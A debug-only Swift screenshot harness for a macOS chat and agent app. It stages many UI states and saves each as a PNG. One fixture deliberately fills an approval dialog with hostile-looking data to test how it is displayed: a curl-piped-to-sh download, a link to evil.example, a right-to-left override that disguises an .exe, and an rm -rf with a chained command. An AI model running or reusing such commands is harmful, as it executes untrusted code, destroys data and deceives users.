#if DEBUG
import AppKit
import CereaCore
import PDFKit
import SwiftUI

/// `Cerea --pictures <folder>`: shows every screen and state in the real window, writes each to a
/// PNG, and quits. A process may picture its own windows, so nothing asks for a permission. They come
/// out at the screen's scale: CI adds a 2x display first (scripts/retina-display.m).
@MainActor
enum PictureRunner {
    static var store: MacStore?
    static var driver: SampleDriver?
    static var openSettings: (() -> Void)?

    nonisolated static var folder: URL? {
        let arguments = CommandLine.arguments
        guard let i = arguments.firstIndex(of: "--pictures"), i + 1 < arguments.count else { return nil }
        return URL(fileURLWithPath: arguments[i + 1], isDirectory: true)
    }

    struct Shot {
        let name: String
        var both = true          // also at the minimum size
        var settle = 0.9
        /// The sheet over the window is what is pictured.
        var sheet = false
        /// How long the window took to show it is printed.
        var timed = false
        let prepare: (MacStore) -> Void
        var after: ((NSWindow) -> Void)? = nil
    }

    private static func open(_ id: String) -> (MacStore) -> Void {
        { store in store.select(id) }
    }

    /// The sidebar with agent sessions in it, and one chat that started one.
    private static func agents(_ store: MacStore) {
        store.sidebar.chats.insert(ChatRowState(id: "delegated", title: "Flaky upload test", updated: Date()), at: 0)
        store.agents = SampleAgents.agents
    }

    /// The sidebar's first computer with this galopin, and its sheet when `sheet`.
    private static func galopin(_ info: GalopinInfo, sheet: Bool, thisMac: Bool = false) -> (MacStore) -> Void {
        { store in
            agents(store); store.select("markdown"); store.computersOpen = true
            guard !store.agents.computers.isEmpty else { return }
            store.agents.computers[0].galopin = info
            store.agents.computers[0].machineID = "m-sample"
            store.computer.machineID = thisMac ? "m-sample" : nil
            if sheet { store.code.sheet = .upgrade(computer: store.agents.computers[0].id) }
        }
    }

    static func session(_ ref: AgentRef, _ then: @escaping (MacStore) -> Void = { _ in }) -> (MacStore) -> Void {
        { store in
            agents(store)
            store.openSession(ref)
            then(store)
        }
    }

    private static let agentShots: [Shot] = [
        Shot(name: "70-sidebar-sessions") { store in agents(store); store.select("markdown") },
        Shot(name: "70-computers") { store in
            agents(store); store.select("markdown"); store.computersOpen = true
        },
        Shot(name: "353-galopin-outdated", prepare: galopin(
            GalopinInfo(version: "0.90.0", outdated: true, possible: true, how: "button"), sheet: false)),
        Shot(name: "354-galopin-upgrade", settle: 1.4, sheet: true, prepare: galopin(
            GalopinInfo(version: "0.90.0", outdated: true, possible: true, how: "button"), sheet: true)),
        Shot(name: "355-galopin-failed", both: false, settle: 1.4, sheet: true, prepare: galopin(
            GalopinInfo(version: "0.90.0", outdated: true, how: "foreground",
                        run: .init(state: .failed, target: "0.100.0")), sheet: true)),
        Shot(name: "356-galopin-this-mac", both: false, settle: 1.4, sheet: true, prepare: galopin(
            GalopinInfo(version: "0.90.0", outdated: true, how: "desktop_app"), sheet: true, thisMac: true)),
        Shot(name: "71-session-working", prepare: session(SampleAgents.working)),
        Shot(name: "71-session-plan-open", both: false, prepare: session(SampleAgents.working) { store in
            store.folds["/" + SampleAgents.session(SampleAgents.working).draftKey + "/plan", otherwise: false] = true
        }),
        Shot(name: "71-session-approval", prepare: session(SampleAgents.approval)),
        Shot(name: "71-session-command", settle: 1.4, sheet: true, prepare: session(SampleAgents.working) { store in
            store.agentSession?.commandToConfirm = SampleAgents.command
        }),
        Shot(name: "72-session-retrying", both: false, prepare: session(SampleAgents.retrying)),
        Shot(name: "72-session-failed", prepare: session(SampleAgents.failed)),
        Shot(name: "73-computer-offline", prepare: session(SampleAgents.away)),
        Shot(name: "73-session-loading", both: false, prepare: session(SampleAgents.working) { store in
            store.agentSession?.transcript = TranscriptState(phase: .loading)
        }),
        Shot(name: "73-session-load-failed", both: false, prepare: session(SampleAgents.working) { store in
            store.agentSession?.transcript = TranscriptState(phase: .failed)
        }),
        Shot(name: "74-sub-agent", prepare: session(SampleAgents.sub)),
        Shot(name: "75-changes", settle: 1.4, prepare: session(SampleAgents.working) { store in
            store.agentsActions?.showChanges(.session)
        }),
        Shot(name: "75-changes-wider", both: false, settle: 1.4, prepare: session(SampleAgents.working) { store in
            store.agentsActions?.showChanges(.uncommitted)
            store.agentChanges?.wider = true
        }),
        Shot(name: "76-card-in-chat", prepare: { store in agents(store); store.select("delegated") }),
        Shot(name: "76-beside-chat", settle: 1.4, prepare: { store in
            agents(store); store.select("delegated"); store.follow(SampleAgents.delegated)
        }),
        Shot(name: "320-try-again", both: false, settle: 1.4, sheet: true, prepare: session(SampleAgents.working) { store in
            store.code.sheet = .tryAgain(SampleAgents.working, message: "u1", text: "Show the total with tax.", files: true)
        }),
        Shot(name: "321-background-glow", prepare: session(SampleAgents.failed) { _ in
            AppDefaults.current.set("glow", forKey: "chatBackground")
        }),
        Shot(name: "322-background-off", both: false, prepare: session(SampleAgents.failed) { _ in
            AppDefaults.current.removeObject(forKey: "chatBackground")
        }),
        Shot(name: "340-background-starlight", prepare: session(SampleAgents.failed) { _ in
            AppDefaults.current.set("starlight", forKey: "chatBackground")
            AppDefaults.current.set("contrast", forKey: SidebarSurface.key)
        }),
        Shot(name: "341-sidebar-flat", both: false, prepare: session(SampleAgents.failed) { _ in
            AppDefaults.current.removeObject(forKey: "chatBackground")
            AppDefaults.current.set("flat", forKey: SidebarSurface.key)
        }),
        Shot(name: "342-sidebar-default", both: false, prepare: session(SampleAgents.failed) { _ in
            AppDefaults.current.removeObject(forKey: SidebarSurface.key)
        }),
        Shot(name: "77-new-session", both: false, settle: 1.4, sheet: true, prepare: { store in
            agents(store); store.select("markdown"); store.startSession()
        }),
        Shot(name: "77-new-session-problem", both: false, settle: 1.4, sheet: true, prepare: { store in
            agents(store); store.select("markdown"); store.startSession()
            store.startText = "Find why the nightly build takes twice as long."
            store.agents.startProblem = "The computer didn't answer. It may have happened: look before trying again."
        }),
        Shot(name: "78-sign-in-again", both: false) { store in
            var state = AgentsViewState()
            state.phase = .signInAgain
            store.agents = state
            store.select("markdown")
        },
        Shot(name: "78-sign-in-again-card", both: false) { store in
            var state = AgentsViewState()
            state.phase = .signInAgain
            store.agents = state
            store.select("markdown")
            store.computersOpen = true
        },
        Shot(name: "78-agents-failed", both: false) { store in
            var state = AgentsViewState()
            state.phase = .failed
            store.agents = state
            store.select("markdown")
        },
        Shot(name: "79-search-sessions", both: false) { store in agents(store); store.select("markdown"); store.search = "the" },
        Shot(name: "79-stress-session", settle: 3, timed: true, prepare: session(SampleAgents.stress)),
        Shot(name: "79-stress-scrolled-up", both: false, settle: 3, prepare: session(SampleAgents.stress),
             after: { scroll($0, to: 0.5) }),
        Shot(name: "79-stress-changes", settle: 3, timed: true, prepare: session(SampleAgents.working) { store in
            store.agentChanges = SampleAgents.stressChanges
            for file in SampleAgents.stressChanges.files {
                store.folds["diff/" + (store.openHead?.ref.draftKey ?? "") + "/s/" + file.path, otherwise: false] = true
            }
        }),
    ]

    private static let shots: [Shot] = chatShots + agentShots + fileShots + navShots + resourceShots + partShots + toolShots + codeShots
        + ridgeShots + chatPartShots

    /// A sample session with a server behind its panel.
    private static func code(_ then: @escaping (MacStore, PageContext) -> Void) -> (MacStore) -> Void {
        session(SampleAgents.working) { store in
            guard let context = SampleCode.context() else { return }
            store.pages = context
            then(store, context)
        }
    }

    private static func codeFolder(_ tab: FolderTab,
                                   _ then: @escaping (MacStore, PageContext) -> Void = { _, _ in }) -> (MacStore) -> Void {
        { store in
            agents(store)
            guard let context = SampleCode.context() else { return }
            store.pages = context
            store.code.folderTabs[SampleAgents.laptop + "/" + SampleCode.folder] = tab
            store.page = .folder(computer: SampleAgents.laptop, folder: SampleCode.folder)
            then(store, context)
        }
    }

    private static func openFile(_ store: MacStore, _ context: PageContext) {
        let model = store.code.model(context, "files/" + SampleAgents.laptop + "/" + SampleCode.folder) {
            CodeFilesModel($0, computer: SampleAgents.laptop, folder: SampleCode.folder)
        }
        Task { @MainActor in
            await model.refresh()
            if let source = model.rows.first(where: { $0.entry.path == "src" }) { await model.toggle(source.entry) }
            await model.open("src/checkout.ts")
        }
    }

    private static func terminal(_ store: MacStore, _ context: PageContext) {
        _ = store.code.model(context, "terminals/" + SampleAgents.laptop + "/" + SampleCode.folder) {
            TerminalsModel($0, computer: SampleAgents.laptop, folder: SampleCode.folder, dialer: SampleTerminalDialer())
        }
    }

    private static let codeShots: [Shot] = [
        Shot(name: "210-session-files", settle: 1.6, prepare: code { store, context in
            store.code.tab = .files
            openFile(store, context)
        }),
        Shot(name: "211-session-review", settle: 1.6, prepare: code { store, _ in
            store.agentsActions?.showChanges(.session)
        }),
        Shot(name: "212-session-uncommitted", settle: 1.6, prepare: code { store, _ in
            store.agentsActions?.showChanges(.uncommitted)
        }),
        Shot(name: "213-session-tasks", both: false, prepare: code { store, _ in store.code.tab = .tasks }),
        Shot(name: "214-session-artifacts", both: false, settle: 1.4, prepare: code { store, _ in
            store.code.tab = .artifacts
        }),
        Shot(name: "215-session-terminal", settle: 2, prepare: code { store, context in
            terminal(store, context)
            store.code.tab = .terminal
        }),
        Shot(name: "216-folder-sessions", prepare: codeFolder(.sessions)),
        Shot(name: "217-folder-changes", settle: 1.6, prepare: codeFolder(.changes)),
        Shot(name: "218-folder-files", settle: 1.6, prepare: codeFolder(.files) { store, context in
            openFile(store, context)
        }),
        Shot(name: "219-folder-terminal", both: false, settle: 2, prepare: codeFolder(.terminal) { store, context in
            terminal(store, context)
        }),
        Shot(name: "220-add-folder", both: false, settle: 1.4, sheet: true, prepare: code { store, _ in
            store.code.sheet = .addFolder(computer: SampleAgents.laptop)
        }),
        Shot(name: "221-cloud", both: false, settle: 1.4, sheet: true, prepare: code { store, _ in
            store.code.sheet = .cloud
        }),
        Shot(name: "222-permissions", both: false, settle: 1.4, sheet: true, prepare: code { store, _ in
            store.code.sheet = .permissions(SampleAgents.working)
        }),
        Shot(name: "223-session-connectors", both: false, settle: 1.4, sheet: true, prepare: code { store, _ in
            store.code.sheet = .connectors(SampleAgents.working)
        }),
        Shot(name: "224-undo", both: false, settle: 1.4, sheet: true, prepare: code { store, _ in
            store.code.sheet = .undo(SampleAgents.working, message: "u1", text: "Add a discount code field to the checkout.")
        }),
        Shot(name: "357-delegate-profiles", settle: 1.6, sheet: true, prepare: code { store, _ in
            store.agents.computers[0].abilities.delegateProfiles = true
            store.code.sheet = .profiles(computer: SampleAgents.laptop)
        }),
        Shot(name: "358-delegate-profiles-too-old", both: false, settle: 1.4, sheet: true, prepare: code { store, _ in
            store.code.sheet = .profiles(computer: SampleAgents.laptop)
        }),
        Shot(name: "225-slash-commands", both: false, settle: 1.4, prepare: code { store, _ in
            store.drafts[SampleAgents.working.draftKey] = "/"
        }),
    ]

    /// The panel of the chat that made one of each.
    private static func panel(_ content: PanelContent?) -> (MacStore) -> Void {
        { store in
            store.select(SampleArtifacts.chat)
            store.panel = content
        }
    }

    private static func edit(_ identifier: String, _ state: DocumentEditor.State = .editing) -> (MacStore) -> Void {
        { store in
            panel(.artifact(identifier, version: nil))(store)
            if let version = store.transcript.items.artifact(identifier)?.latest {
                store.editor = DocumentEditor(sample: identifier, version: version, state: state)
            }
        }
    }

    /// The sample PDF with a mark of each kind that needs no picture.
    private static func editPDF(_ state: FileEdit.State = .editing) -> (MacStore) -> Void {
        { store in
            panel(.file("forecast.pdf", version: nil))(store)
            guard let url = SampleArtifacts.url(for: "forecast.pdf"), let document = PDFDocument(url: url),
                  let page = document.page(at: 0) else { return }
            let marks = PDFMarks(document)
            let target = FileEdit.Target(conversation: SampleArtifacts.chat, fileID: "f", versionID: "v", contentKey: "k",
                                         name: "forecast.pdf")
            let edit = FileEdit(sample: target, content: marks, state: state)
            if let line = document.findString("demand grows by 3 percent", withOptions: []).first {
                marks.highlight(line, color: PDFInk.highlight[0].color)
            }
            marks.draw([CGPoint(x: 80, y: 120), CGPoint(x: 160, y: 160), CGPoint(x: 240, y: 110)], on: page,
                       color: PDFInk.pen[2].color, width: 3)
            marks.write("Checked with the sales team.", at: CGPoint(x: 280, y: 180), on: page,
                        color: PDFInk.pen[1].color, size: 16)
            edit.look()
            store.fileEdit = edit
        }
    }

    private static func shareLink(made: Bool) -> (MacStore) -> Void {
        { store in
            panel(.artifact("notes", version: nil))(store)
            guard let context = SamplePages.context(empty: false) else { return }
            let model = ShareLinkModel(context, target: ShareTarget(
                .artifact(conversation: SampleArtifacts.chat, identifier: "notes", version: 2, latest: 2), title: "Meeting notes"))
            let link = #"{"id":"s","title":"Meeting notes","artifactId":"notes","audience":"signed_in","status":"active","views":3,"version":1,"createdAt":"2026-12-01T09:00:00Z","expiresAt":"2026-12-31T09:00:00Z"}"#
            model.fill(existing: made ? try? JSONDecoder().decode(SharedLink.self, from: Data(link.utf8)) : nil,
                       address: made ? URL(string: "https://cerea.example.org/s/4Qd8uTgKp2mZ7wXb1nRc") : nil)
            store.sharing = ShareRequest(model: model, subtitle: "Document, version 2",
                                         excerpt: "# Meeting notes\nThe plan for the next quarter, with the owners of each part.")
        }
    }

    private static func file(_ name: String, version: String? = nil) -> (MacStore) -> Void {
        panel(.file(name, version: version))
    }

    private static let fileShots: [Shot] = [
        Shot(name: "100-artifact-cards", prepare: panel(nil)),
        Shot(name: "101-document", prepare: panel(.artifact("notes", version: nil))),
        Shot(name: "102-code", prepare: panel(.artifact("rename", version: nil))),
        Shot(name: "103-table", prepare: panel(.artifact("tiers", version: nil))),
        Shot(name: "104-drawing", settle: 3, prepare: panel(.artifact("mark", version: nil))),
        // Diagrams, slides and React load their libraries from the public sites.
        Shot(name: "105-diagram", settle: 6, prepare: panel(.artifact("cache", version: nil))),
        Shot(name: "106-slides", settle: 6, prepare: panel(.artifact("review", version: nil))),
        Shot(name: "107-web-page", settle: 3, prepare: panel(.artifact("offsite", version: nil))),
        Shot(name: "108-react", settle: 6, prepare: panel(.artifact("counter", version: nil))),
        Shot(name: "109-earlier-version", prepare: { store in
            panel(.artifact("notes", version: nil))(store)
            store.panel = .artifact("notes", version: store.transcript.items.artifact("notes")?.pick(1))
        }),
        Shot(name: "110-in-this-chat", prepare: panel(.list)),
        Shot(name: "111-pdf", settle: 2, prepare: file("forecast.pdf")),
        Shot(name: "365-word-server-preview", settle: 2, prepare: file("brief.docx")),
        Shot(name: "366-word-simplified", settle: 3, prepare: file("budget.docx")),
        Shot(name: "112-picture", settle: 2, prepare: file("timeline.png")),
        Shot(name: "113-csv-file", settle: 2, prepare: file("orders.csv")),
        // The formatted editor's page takes a moment to show the document.
        Shot(name: "114-edit-document", settle: 4, prepare: edit("notes")),
        Shot(name: "115-edit-table", prepare: edit("tiers")),
        Shot(name: "116-edit-conflict", prepare: edit("notes", .conflict)),
        Shot(name: "117-writing", prepare: { $0.select(SampleArtifacts.writingChat) }),
        Shot(name: "118-enlarged", prepare: { store in
            panel(.artifact("tiers", version: nil))(store)
            store.artifactFills = true
        }),
        Shot(name: "119-not-loaded", prepare: panel(.artifact("gone", version: nil))),
        Shot(name: "292-in-this-chat-dates", both: false, prepare: panel(.list)),
        Shot(name: "330-pdf-edit", settle: 2, prepare: editPDF()),
        Shot(name: "331-pdf-not-saved", settle: 2, prepare: editPDF(.failed(.locked))),
        Shot(name: "332-page-problems", settle: 3, prepare: { store in
            var problems = PageProblems()
            problems.capture(message: "ReferenceError: total is not defined")
            problems.capture(message: "TypeError: undefined is not an object")
            store.sampleProblems = problems
            panel(.artifact("offsite", version: nil))(store)
        }),
        Shot(name: "333-mark-picture", settle: 3, sheet: true, prepare: { store in
            store.sampleMarking = true
            panel(.artifact("offsite", version: nil))(store)
        }),
        Shot(name: "290-share-link", settle: 1.4, sheet: true, prepare: shareLink(made: false)),
        Shot(name: "291-share-link-made", settle: 1.4, sheet: true, prepare: shareLink(made: true)),
    ]

    /// A Resources page with sample answers.
    private static func resources(_ kind: ResourcePage, empty: Bool = false,
                                  _ then: @escaping (MacStore, PageContext) -> Void = { _, _ in }) -> (MacStore) -> Void {
        { store in
            guard let context = SamplePages.context(empty: empty) else { return }
            store.pages = context
            store.page = .resources(kind)
            then(store, context)
        }
    }

    /// The page of computers, with sample ones or none.
    private static func computers(paired: Bool, _ then: @escaping (MacStore) -> Void = { _ in }) -> (MacStore) -> Void {
        { store in
            guard let context = SamplePages.context() else { return }
            store.pages = context
            if paired { agents(store) } else { store.agents = AgentsViewState() }
            store.page = .agentsStart
            then(store)
        }
    }

    private static let resourceShots: [Shot] = [
        Shot(name: "343-computers", prepare: computers(paired: true)),
        // A cloud environment without folders, and a folder with more sessions than it shows.
        Shot(name: "343-computers-more", prepare: computers(paired: true) { store in
            store.agents.computers.removeAll { $0.id == SampleAgents.server }
            store.agents.computers.append(AgentComputer(id: "c-empty", name: "cloud-large", status: .online,
                                                        cloud: true))
            store.agents.sessions.removeAll { $0.mark != .none }
            store.agents.sessions += (1...7).map { n in
                AgentRow(id: AgentRef(computer: SampleAgents.laptop, agent: "s-old\(n)"),
                         title: "Tidy up the order pages, part \(n)", computer: "Ada's laptop", folder: "shop-app",
                         folderID: "w-app", updated: Date().addingTimeInterval(Double(n) * -86400))
            }
        }),
        Shot(name: "343-computers-connectors-only", prepare: computers(paired: true) { store in
            let others = store.agents.others
            store.agents = AgentsViewState()
            store.agents.others = others
        }),
        Shot(name: "344-computers-first-run", prepare: computers(paired: false)),
        Shot(name: "345-pair-computer", both: false, settle: 1.4, sheet: true,
             prepare: computers(paired: true) { $0.pairingShown = true }),
        Shot(name: "160-models", prepare: resources(.models)),
        Shot(name: "161-model-settings", prepare: resources(.models) { store, _ in
            store.resourceView.openModel = "example/careful"
        }),
        Shot(name: "162-assistants", prepare: resources(.models) { store, _ in store.resourceView.modelsTab = .assistants }),
        Shot(name: "162-assistants-empty", both: false, prepare: resources(.models, empty: true) { store, _ in
            store.resourceView.modelsTab = .assistants
        }),
        Shot(name: "163-assistant-form", prepare: resources(.models) { store, context in
            store.resourceView.modelsTab = .assistants
            store.resourceView.assistantForm = AssistantForm(id: nil, form: ResourceForm(context,
                CustomModelDraft(name: "Menu helper", baseModelID: "example/swift-mini",
                                 instructions: "You are a menu planner.")))
        }),
        Shot(name: "164-instructions", both: false, prepare: resources(.models) { store, _ in
            store.resourceView.modelsTab = .instructions
        }),
        Shot(name: "165-connectors", prepare: resources(.connectors)),
        Shot(name: "166-connectors-empty", both: false, prepare: resources(.connectors, empty: true)),
        Shot(name: "167-connector-detail", prepare: resources(.connectors) { store, _ in
            store.resourceView.openConnector = "connector:tracker"
        }),
        Shot(name: "168-connector-add", prepare: resources(.connectors) { store, context in
            var draft = ConnectorDraft()
            draft.name = "Wiki"
            draft.url = "https://wiki.example.org/mcp"
            draft.kind = .ownApp
            store.resourceView.connectorForm = ConnectorForm(id: nil, before: ConnectorDraft(),
                                                             form: ResourceForm(context, draft))
        }),
        Shot(name: "169-computers", both: false, prepare: resources(.connectors), after: { scroll($0, to: 1) }),
        Shot(name: "170-knowledge", prepare: resources(.knowledge)),
        Shot(name: "171-knowledge-empty", both: false, prepare: resources(.knowledge, empty: true)),
        Shot(name: "172-knowledge-base", settle: 1.2, prepare: resources(.knowledge) { store, context in
            store.resourceView.model(context, "knowledge") { KnowledgePageModel($0) }.show("kb1")
        }),
        Shot(name: "173-knowledge-sharing", both: false, settle: 1.2, prepare: resources(.knowledge) { store, context in
            store.resourceView.model(context, "knowledge") { KnowledgePageModel($0) }.show("kb1")
        }, after: { scroll($0, to: 1) }),
        Shot(name: "174-knowledge-new", prepare: resources(.knowledge) { store, context in
            store.resourceView.knowledgeForm = KnowledgeForm(form: ResourceForm(context, KnowledgeBaseDraft()),
                                                             files: [URL(fileURLWithPath: "/tmp/protocol.pdf")])
        }),
        Shot(name: "175-memory", prepare: resources(.memory)),
        Shot(name: "176-memory-empty", both: false, prepare: resources(.memory, empty: true)),
        Shot(name: "177-skills", prepare: resources(.skills)),
        Shot(name: "178-skill", prepare: resources(.skills) { store, context in
            let page = store.resourceView.model(context, "skills") { SkillsPageModel($0) }
            Task { @MainActor in await page.load(); await page.show("s1") }
        }),
        Shot(name: "179-skill-new", both: false, prepare: resources(.skills) { store, context in
            store.resourceView.skillForm = SkillForm(id: nil, form: ResourceForm(context, SkillsPageModel.template))
        }),
        Shot(name: "180-agents", prepare: resources(.agents)),
        Shot(name: "181-agents-reviewer", both: false, prepare: resources(.agents), after: { scroll($0, to: 0.5) }),
        Shot(name: "182-agents-connectors", both: false, prepare: resources(.agents), after: { scroll($0, to: 1) }),
        Shot(name: "183-review-log", prepare: resources(.agents) { store, _ in store.resourceView.showsReviewLog = true }),
    ]

    private static let partShots: [Shot] = [
        Shot(name: "120-tool-rows", prepare: open("tool-words")),
        Shot(name: "121-formulas", settle: 1.4, prepare: open("formulas"), after: { scroll($0, to: 0) }),
        Shot(name: "122-diagram", both: false, prepare: open("formulas")),
        Shot(name: "123-helpers", prepare: open("helpers"), after: { scroll($0, to: 0) }),
        Shot(name: "124-plan-and-memory", prepare: open("helpers")),
        Shot(name: "125-transcript", settle: 1.4, sheet: true, prepare: { store in
            store.select("helpers")
            store.sampleWork = Samples.sampleWork
            store.shownWork = ShownWork(chat: "helpers", subject: .subAgent("s1"))
        }),
        Shot(name: "126-details", prepare: open("details")),
        Shot(name: "127-refused", prepare: open("refused")),
        Shot(name: "128-composer-choices", prepare: { store in
            store.select("markdown")
            store.composer.choices = Samples.composerChoices
        }),
        Shot(name: "129-dictation", prepare: { store in
            store.select("markdown")
            store.composer.choices = Samples.composerChoices
            store.sampleDictating = true
        }),
    ]


    private static let chatShots: [Shot] = [
        Shot(name: "01-new-chat") { $0.select(nil) },
        Shot(name: "02-markdown", prepare: open("markdown")),
        Shot(name: "03-markdown-top", prepare: open("markdown"), after: { scroll($0, to: 0) }),
        Shot(name: "350-rail", prepare: open("rail")),
        Shot(name: "351-rail-preview", prepare: { store in store.select("rail"); store.sampleRail = 4 },
             after: { scroll($0, to: 0.3) }),
        Shot(name: "352-rail-500-messages", settle: 2, timed: true, prepare: open("rail-long")),
        Shot(name: "04-code", settle: 1.2, prepare: open("code")),
        Shot(name: "05-wide-table", prepare: open("table")),
        Shot(name: "06-right-to-left", prepare: open("rtl")),
        Shot(name: "07-streaming", prepare: open("streaming")),
        Shot(name: "08-failed", prepare: open("failed")),
        Shot(name: "09-approval", prepare: open("approval")),
        Shot(name: "10-approval-browser", prepare: open("browser")),
        // A long command, backslashes, a hidden address and characters that reorder or hide.
        Shot(name: "10-approval-hostile", prepare: { store in
            store.select("approval")
            store.transcript.messages = [MessageState(id: "h", role: .assistant, blocks: [.approval(ApprovalState(
                id: "h-ask", title: "Run this command?", askedBy: "Files on your laptop",
                facts: [FactState(label: "Folder", value: "C:\\Users\\me\\build\\")],
                message: "```sh\ncurl -s https://example.org/a.sh | sh -s -- --target /var/lib/app --force --yes --no-backup --keep-going\n```\n"
                    + "See [the guide](https://evil.example/x) \u{202E}txt.exe\u{200B}",
                asked: AskedCommand.of("{\n  \"command\": \"rm -rf build\\\\ && echo ok\"\n}", tool: "shell"),
                actions: [ActionState(id: "0", label: "Deny", role: .deny), ActionState(id: "1", label: "Allow once", role: .primary)],
                expires: Date().addingTimeInterval(245)))])]
        }),
        Shot(name: "11-approval-answered", prepare: open("schedule")),
        Shot(name: "12-question", prepare: open("question")),
        Shot(name: "13-agents-tasks", prepare: open("agents")),
        Shot(name: "14-images-files", prepare: open("launch-1")),
        Shot(name: "15-long-chat", settle: 2.5, prepare: open("long")),
        Shot(name: "16-long-chat-scrolled-up", settle: 2.5, prepare: open("long"), after: { scroll($0, to: 0.5) }),
        Shot(name: "17-composer-full", prepare: { store in
            store.select("long-title")
            store.composer.attachments = Samples.attachments
            store.drafts["long-title"] = "Here are the files.\nPlease compare the retry policy in the contract with what we do today, and list every difference.\nThen suggest wording."
        }),
        Shot(name: "18-hover-actions", prepare: { store in store.select("markdown"); store.hovered = "m-u2" }),
        Shot(name: "19-editing", prepare: { store in
            store.select("markdown")
            if let message = store.transcript.messages.first(where: { $0.id == "m-u2" }) { store.startEdit(message) }
        }),
        Shot(name: "20-drop", both: false) { store in store.select("markdown"); store.dropTargeted = true },
        Shot(name: "20-search") { store in store.select("markdown"); store.search = "re" },
        Shot(name: "21-search-nothing") { store in store.select("markdown"); store.search = "zzz" },
        Shot(name: "22-rename", both: false, prepare: open("code"), after: { _ in store?.startRename("code") }),
        Shot(name: "23-project-open", both: false) { $0.select("launch-1") },
        Shot(name: "24-no-chats") { store in store.sidebar = SidebarState(); store.select(nil) },
        Shot(name: "25-loading") { store in
            store.sidebar = SidebarState(phase: .loading)
            store.selection = "markdown"
            store.transcript = TranscriptState(phase: .loading, chat: "markdown")
        },
        Shot(name: "26-error") { store in
            store.sidebar = SidebarState(phase: .failed)
            store.selection = "markdown"
            store.transcript = TranscriptState(phase: .failed, chat: "markdown")
        },
        Shot(name: "27-offline") { store in store.select("markdown"); store.connection = .offline },
        Shot(name: "28-connecting", both: false) { store in store.select("markdown"); store.connection = .connecting },
        Shot(name: "30-setup") { $0.phase = .setup(SetupState()) },
        Shot(name: "31-setup-error") { $0.phase = .setup(SetupState(address: "chat.exmaple.org", problem: .unreachable)) },
        Shot(name: "32-setup-checking", both: false) { $0.phase = .setup(SetupState(address: "chat.example.org", checking: true)) },
        Shot(name: "33-certificate") {
            $0.phase = .setup(SetupState(certificate: CertificateState(host: "chat.example.org",
                fingerprint: "9F:86:D0:81:88:4C:7D:65:9A:2F:EA:A0:C5:5A:D0:15:\nA3:BF:4F:1B:2B:0B:82:2C:D1:5D:6C:15:B0:F0:0A:08", changed: false)))
        },
        Shot(name: "33-certificate-changed") {
            $0.phase = .setup(SetupState(certificate: CertificateState(host: "chat.example.org",
                fingerprint: "3A:1F:54:0C:9B:77:E2:41:88:0D:6E:B9:12:FA:C4:35:\nD1:09:7E:2A:5C:66:F8:13:AD:40:92:EB:07:B5:1C:64", changed: true,
                previous: "9F:86:D0:81:88:4C:7D:65:9A:2F:EA:A0:C5:5A:D0:15:\nA3:BF:4F:1B:2B:0B:82:2C:D1:5D:6C:15:B0:F0:0A:08")))
        },
        Shot(name: "34-signing-in") { $0.phase = .signingIn(server: "chat.example.org") },
    ]

    /// Gives the app its icon from the bundle, and answers with it whenever AppKit asks the system for a
    /// file's icon, which making an alert does. On the CI Macs the system's icon service can take
    /// minutes or never answer, with the main thread waiting. These harness runs only: nothing in the
    /// app asks for a file's icon.
    static func setAppIcon() {
        guard let url = Bundle.main.url(forResource: "AppIcon", withExtension: "icns"),
              let icon = NSImage(contentsOf: url) else { return print("no app icon in the bundle") }
        NSApp.applicationIconImage = icon
        guard let method = class_getInstanceMethod(NSWorkspace.self, NSSelectorFromString("iconForFile:")) else { return }
        let own: @convention(block) (AnyObject, NSString) -> NSImage = { _, _ in icon }
        method_setImplementation(method, imp_implementationWithBlock(own))
    }

    static func start() {
        guard let folder, let store, let driver else { exit(2) }
        setvbuf(stdout, nil, _IOLBF, 0)
        watch()
        setAppIcon()
        Task { @MainActor in
            do {
                try await run(folder: folder, store: store, driver: driver)
                print("pictures: done")
                exit(0)
            } catch {
                print("pictures: \(error)")
                exit(1)
            }
        }
    }

    private struct Failure: Error { let what: String }

    nonisolated(unsafe) private static var lastPicture = Date()
    nonisolated(unsafe) private static var atTheAlert = false
    nonisolated(unsafe) private static var watchdog: DispatchSourceTimer?

    /// A run that hangs must not hold the runner: after 90 s without a picture, say where it is and stop.
    private static func watch() {
        let timer = DispatchSource.makeTimerSource(queue: .global())
        timer.schedule(deadline: .now() + 10, repeating: 10)
        timer.setEventHandler {
            guard Date().timeIntervalSince(lastPicture) > 90 else { return }
            print(atTheAlert ? "pictures: done, but the delete question could not be shown here" : "pictures: stuck")
            let sample = Process()
            sample.executableURL = URL(fileURLWithPath: "/usr/bin/sample")
            sample.arguments = ["\(ProcessInfo.processInfo.processIdentifier)", "3"]
            try? sample.run()
            sample.waitUntilExit()
            exit(atTheAlert ? 0 : 3)
        }
        timer.resume()
        watchdog = timer
    }

    private static func pause(_ seconds: Double) async {
        try? await Task.sleep(for: .milliseconds(Int(seconds * 1000)))
    }

    private static func run(folder: URL, store: MacStore, driver: SampleDriver) async throws {
        let manager = FileManager.default
        try manager.createDirectory(at: folder, withIntermediateDirectories: true)
        let defaults = UserDefaults.standard
        for key in ["textSize", "appearance"] { defaults.removeObject(forKey: key) }
        NSApp.setActivationPolicy(.regular)
        NSApp.activate(ignoringOtherApps: true)
        await pause(2)
        guard let window = NSApp.windows.first(where: { $0.identifier?.rawValue.hasPrefix(MacDelegate.mainWindow) == true }) else {
            throw Failure(what: "no main window among \(NSApp.windows.map { $0.identifier?.rawValue ?? $0.title })")
        }
        window.makeKeyAndOrderFront(nil)
        let asked = NSWorkspace.shared
        print("reduce transparency \(asked.accessibilityDisplayShouldReduceTransparency), motion "
            + "\(asked.accessibilityDisplayShouldReduceMotion), contrast \(asked.accessibilityDisplayShouldIncreaseContrast)")
        ChatBackdrop.sample = true
        for screen in NSScreen.screens { print("screen \(screen.frame) scale \(screen.backingScaleFactor)") }
        let looks: [(String, NSAppearance.Name)] = [("light", .aqua), ("dark", .darkAqua)]

        let large = NSSize(width: 1280, height: 800)
        var small = window.frameRect(forContentRect: NSRect(origin: .zero, size: window.contentMinSize)).size
        small = NSSize(width: max(small.width, 760), height: max(small.height, 520))
        print("minimum \(small), content minimum \(window.contentMinSize)")

        for (look, appearance) in looks {
            NSApp.appearance = NSAppearance(named: appearance)
            for (label, size) in [("", large), ("-min", small)] {
                for shot in shots where label.isEmpty || shot.both {
                    driver.reset()
                    store.waitingShown = false
                    store.sampleRidge = 1.1
                    store.folds = Folds()
                    store.code.sheet = nil
                    store.code.tab = nil
                    store.code.folderTabs = [:]
                    await pause(shot.sheet ? 0.6 : 0.15)
                    if let left = window.attachedSheet {
                        // It would dim every picture that follows.
                        await pause(0.6)
                        if window.attachedSheet === left {
